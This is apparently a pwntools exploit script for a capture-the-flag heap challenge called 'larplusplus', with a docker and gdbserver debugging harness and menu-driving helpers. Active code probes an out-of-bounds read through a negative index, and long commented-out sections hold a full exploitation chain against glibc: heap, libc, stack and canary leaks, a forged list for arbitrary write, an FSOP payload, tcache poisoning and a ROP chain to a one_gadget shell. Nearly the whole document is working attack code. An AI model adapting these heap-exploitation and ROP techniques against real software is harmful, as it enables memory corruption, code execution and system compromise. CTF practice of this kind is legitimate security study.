from pwn import *

import os
import subprocess
elf = context.binary = ELF("./src/main")
context.log_level = "debug"

libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
# io = process()



CONTAINER = "larplusplus"
GDB_PORT = 23946

def docker(*cmd, check=False):
  return subprocess.run(["docker", *cmd], capture_output=True, text=True, check=check)


if args.GDB:
  # debug the binary running inside the docker container:
  # gdbserver runs in the container, gdb on the host connects to it over the docker network
  if docker("inspect", CONTAINER).returncode != 0:
    log.error(f"container {CONTAINER} is not running (docker compose up -d)")

  if not docker("exec", CONTAINER, "sh", "-c", "command -v gdbserver").stdout.strip():
    log.info("installing gdbserver inside the container (one-time)...")
    docker(
      "exec",
      CONTAINER,
      "sh",
      "-c",
      "apt-get update -qq && apt-get install -y -qq gdbserver",
      check=True,
    )

  # kill leftover gdbserver from a previous run so the port is free
  docker("exec", CONTAINER, "sh", "-c", "pkill -x gdbserver 2>/dev/null")

  # challenge runs under gdbserver; its stdin/stdout is our io tube
  devnull = os.open(os.devnull, os.O_WRONLY)  # keep gdbserver chatter out of the tube
  io = process(
    [
      "docker",
      "exec",
      "-i",
      CONTAINER,
      "gdbserver",
      "--once",
      f"0.0.0.0:{GDB_PORT}",
      "/challenge/main",
    ],
    stderr=devnull,
  )
  # sleep(2)

  # the container is reachable from the host directly by its docker IP
  ip = (
    docker(
      "inspect",
      "-f",
      "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}",
      CONTAINER,
    ).stdout.strip()
    or "127.0.0.1"
  )

  if os.environ.get("TMUX"):
    context.terminal = ["tmux", "splitw", "-h"]

  run_in_new_terminal(
    [
      "gdb",
      "-q",
      "./main",
      "-ex",
      "set pagination off",
      "-ex",
      "set confirm off",
      "-ex",
      "set sysroot target:",  # load libc symbols from the container, not the host
      "-ex",
      "break *main",
      "-ex",
      "break *make_notes+275",

      "-ex",
      f"target remote {ip}:{GDB_PORT}",
      # "-ex",
      # "continue",
    ],
    kill_at_exit=False,
  )

  log.info(
    f"gdb attached to {ip}:{GDB_PORT}, stopped at main - set breakpoints, then continue"
  )
elif args.REMOTE:
  io = remote("localhost", 1338)
else:
  io = process()


# io = remote("localhost",1337)
def make_notes(name, notes):
  io.sendlineafter(b">>", b"1")
  io.sendlineafter(b"something", name)
  io.sendlineafter(b"soldier!!", notes)


def delete_notes(index):
  io.sendlineafter(b">>", b"2")
  io.sendlineafter(b"not??", str(index))


def read_notes(index):
  io.sendlineafter(b">>", b"3")
  io.sendlineafter(b"index:", str(index))


def read_names(index):
  io.sendlineafter(b">>", b"4")
  io.sendlineafter(b"index:", str(index))


def edit_name(index, name):
  io.sendlineafter(b">>", b"5")
  io.sendlineafter(b"edit", b"name")
  io.sendlineafter(b"index", str(index))
  io.sendlineafter(b"names", name)


def edit_notes(index,notes):
  io.sendlineafter(b">>", b"5")
  io.sendlineafter(b"edit", b"notes")
  io.sendlineafter(b"index:", str(index))
  io.sendlineafter(b"content", notes)


def change_last_wish(data):
  io.sendlineafter(b">>", b"6")
  io.sendlineafter(b"bomb", data)



def deobfuscate(x: int, l: int = 64) -> int:
    p = 0

    for i in range(l * 4, 0, -4):
        v1 = (x & (0xf << i)) >> i
        v2 = (p & (0xf << i + 12 )) >> i + 12
        p |= (v1 ^ v2) << i

    return p




# gdb.attach(
#   io,
#   gdbscript="""
#   # break *0x0000555555556afb
#   # break *0x000055555555694d
#   # break *0x0000555555556c0e
#   # break *0x0000555555556bc0
#   # break *0x0000555555556c2b
#   # break *make_notes+275
#    """
# )

io.recvuntil(b"will")
io.sendline(b"A"*0x1f)


make_notes(b"A"*0x20,b"B"*0x20)
make_notes(b"A"*0x20,b"B"*0x20)
make_notes(b"A"*0x20,b"B"*0x20)

read_names(0x0)
read_names(0x1)

read_notes(0x0)
read_notes(0x1)

delete_notes(0x0)
read_names(-2)
io.recvn(0xfff*0xe)
#tesing if it exits on big output or not



# make_notes(b"A"*0x8,b"B"*0x40)

# delete_notes(0x0)


# make_notes(b"A"*0x20,b"B"*0x410)
# make_notes(b"A"*0x20,b"B"*0x20)

# make_notes(b"A"*0x20,b"B"*0x20)
# make_notes(b"A"*0x20,b"C"*0x20)

# delete_notes(0x0)
# delete_notes(0x0)
# delete_notes(0x0)
# delete_notes(0x0)

# read_names(-157)

# io.recvuntil(b"Name:")
# io.recvn(0x1)

# heap_leak = unpack(io.recvn(0x6),"all")
# log.critical(f"heap leak:{hex(heap_leak)}")


# read_names(-165)

# io.recvuntil(b"Name:")
# io.recvn(0x1)

# libc_leak = unpack(io.recvn(0x6),"all")
# log.critical(f"libc leak:{hex(libc_leak)}")

# libc_base = libc_leak-0x21ace0

# heap_base = deobfuscate(heap_leak)
# heap_base= heap_base-0x12170
# log.critical(f"heap base:{hex(heap_base)}")

# #heap done
# # libc done
# #forge list to get arb write
# ref = heap_base+0x13f20+0x10

# #
# payload_ = b"A"*0x1f+pack(ref)+pack(0x0)+p8(0x0)*0x8+p8(0x0)*0x6

# change_last_wish(payload_)






# # ############FSOP####################

# # libc.address = libc_base

# # pop_rdi = libc_base + 0x000000000002A3E5
# # bin_sh = libc_base + 0x1D8678
# # gets = libc_base + 0x80520
# # system = libc_base + 0x50D70
# # ret = libc_base + 0x00000000000BAAF9
# # call_rax = libc_base + 0x00000000000E5668
# # pop_rax_pop_rdi_call_rax = libc_base + 0x0000000000125A80
# # pop_rsi = 0x000000000002BE51 + libc_base
# # pop_rdx_rbx = libc_base + 0x00000000000904A9


# # LIBC = libc_base
# # # system = libc_base + 0x50cff
# # system = 0xdeadbeef
# # payload = p32(0x0)  # 0
# # payload += p32(0x0)
# # payload += pack(system + 0x8)  # 8
# # payload += pack(system)  # 10 system
# # payload += pack(system)  # 18 system
# # payload += pack(0x0)  # 20
# # payload += pack(0x0)  # 28
# # payload += pack(0x0)  # 30
# # payload += pack(libc_base + 0x21B780)  # 38
# # payload += pack(0x0)  # 40
# # payload += p8(0x0) * 0x10
# # payload += b"/bin/sh\x00"
# # payload += pack(0x0)
# # payload += pack(LIBC + 0x0000000000166247)  # gadget
# # payload += p8(0x0) * 0x18
# # payload += pack(LIBC + 0x21B748)  # lock

# # payload += pack(0x0) * 0x2
# # payload += pack(LIBC + 0x21B6C0)  # widedata
# # payload += p8(0x0) * (0xD8 - 0xA0 - 0x8)
# # payload += pack(LIBC + 0x2170A8)  # IO_Wfile_underflow

# # reply = payload

# # stderr = (libc_base+0x21b6a0)
# # print(hex(system))



# length = 0x1

# payload = pack(ref+0x20)+pack(0xdeadbeef)
# payload+=pack(length)+pack(0x1)
# payload+=pack(ref+0x50)+pack(ref)
# payload+=pack(heap_base+0x13550)+pack(0x18)
# payload+=b"A"*0x8+pack(0x0)

# payload+=pack(ref)+pack(0xdeadbeef)
# payload+=pack(heap_base+0x131d0)+pack(0x8)
# payload+=b"A"*0x8+pack(0x0)

# payload+=b"C"*(0x600-len(payload))
# print(len(payload))


# make_notes(payload,b"A"*0x8)
# print(hex(ref))

# edit_notes(0x0,pack(heap_base+0x13510)+pack(0x8)+pack(0x8))

# read_names(0x0)


# io.recvuntil(b"Name:")
# io.recvn(0x1)

# stack_leak = unpack(io.recvn(0x6),"all")
# log.critical(f"stack leak {hex(stack_leak)}")

# edit_notes(0x0,pack(stack_leak+0x100)+pack(0x8)+pack(0x8))

# read_names(0x0)


# io.recvuntil(b"Name:")
# io.recvn(0x1)

# canary = unpack(io.recvn(0x8),"all")
# print(hex(canary))

# one_gadget = libc_base+0xebc88

# pop_rdi = libc_base+0x000000000002a3e5
# pop_rsi_one_more_ret =libc_base+0x11f367
# pop_rdx = libc_base+0x000000000002be51
# address = (stack_leak-0x70-0x8)^((heap_base+0x131d0)>>12)

# # rop_chain = pack(0xdeadbeef)+pack(pop_rdi)+pack(stack_leak-0x60)+pack(libc_base+0x80470)+pack(libc_base+0x80470)

# print(hex(pop_rdi))
# print(hex(libc_base+0x80470))
# # rop_chain+=b"D"*(0x60-len(rop_chain))





# rop_chain = b"D"*0x60
# rop_chain = pack(heap_base+0x13630+0x78)+pack(pop_rsi_one_more_ret)+pack(0x0)+pack(0x0)+pack(pop_rdx)+pack(0x0)+pack(one_gadget)
# rop_chain+=pack(heap_base+0x270)*0x5



# make_notes(rop_chain,b"B"*0x8)#3
# make_notes(rop_chain,b"B"*0x8)#4
# make_notes(rop_chain,b"B"*0x8)#5

# make_notes(rop_chain,b"B"*0x8) #do not free this #6


# delete_notes(0x3)
# delete_notes(0x3)
# delete_notes(0x3)

# edit_notes(0x1,pack(address))


# make_notes(rop_chain,b"B"*0x8)#3
# print(hex(stack_leak-0x70-0x8))
# print("#########################################################################")
# make_notes(rop_chain,b"B"*0x8)#4





io.interactive()
